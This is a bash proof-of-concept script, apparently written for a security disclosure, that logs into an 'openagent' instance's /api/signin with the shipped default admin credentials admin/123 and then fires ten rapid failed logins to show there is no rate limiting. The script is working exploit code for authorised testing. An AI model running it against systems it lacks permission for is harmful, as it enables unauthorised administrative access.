#!/usr/bin/env bash
# PoC for OA-AUTH-01 / OA-AUTH-02 — openagent default admin credentials + no rate limit.
# Authorised testing only: run against instances you own or have permission to test.
#
# Usage: ./signin_default_admin.sh <base-url>
set -euo pipefail

BASE="${1:?usage: $0 <base-url>}"

echo "[*] POST /api/signin with shipped default credentials admin/123"
curl -sS -i -X POST "$BASE/api/signin" \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"123"}' | head -40

echo
echo "[*] Rate-limit check: 10 rapid attempts (watch for 429/lockout — none expected)"
for i in $(seq 1 10); do
  code=$(curl -sS -o /dev/null -w '%{http_code}' -X POST "$BASE/api/signin" \
    -H 'Content-Type: application/json' \
    -d '{"username":"admin","password":"wrong-'"$i"'"}')
  echo "attempt $i -> HTTP $code"
done
